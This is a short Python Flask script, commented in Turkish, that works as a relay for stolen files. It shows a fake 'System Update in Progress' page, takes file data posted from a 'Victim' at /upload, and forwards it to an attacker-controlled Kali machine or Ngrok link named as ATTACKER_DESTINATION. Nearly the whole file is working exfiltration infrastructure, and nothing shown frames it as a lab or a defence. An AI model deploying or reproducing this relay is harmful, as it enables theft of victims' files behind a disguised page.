import os
from flask import Flask, request
import requests

app = Flask(__name__)

# ÖNEMLİ: Buraya senin Kali'nin (Attacker) o anki dış IP'sini yaz
# Eğer Kali'de Ngrok kullanacaksan Ngrok linkini buraya yazmalısın
ATTACKER_DESTINATION = "http://SENIN_DIS_IP_VEYA_NGROK_LINKIN/receive"

@app.route('/')
def index():
    return "<h1>System Update in Progress...</h1>"

@app.route('/upload', methods=['POST'])
def upload():
    # Victim'den gelen dosyayı yakala
    file_data = request.data
    try:
        # Doğrudan senin Kali'ne pasla
        requests.post(ATTACKER_DESTINATION, data=file_data, timeout=30)
        return "OK", 200
    except Exception as e:
        print(f"Hata: {e}")
        return "Error", 500

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)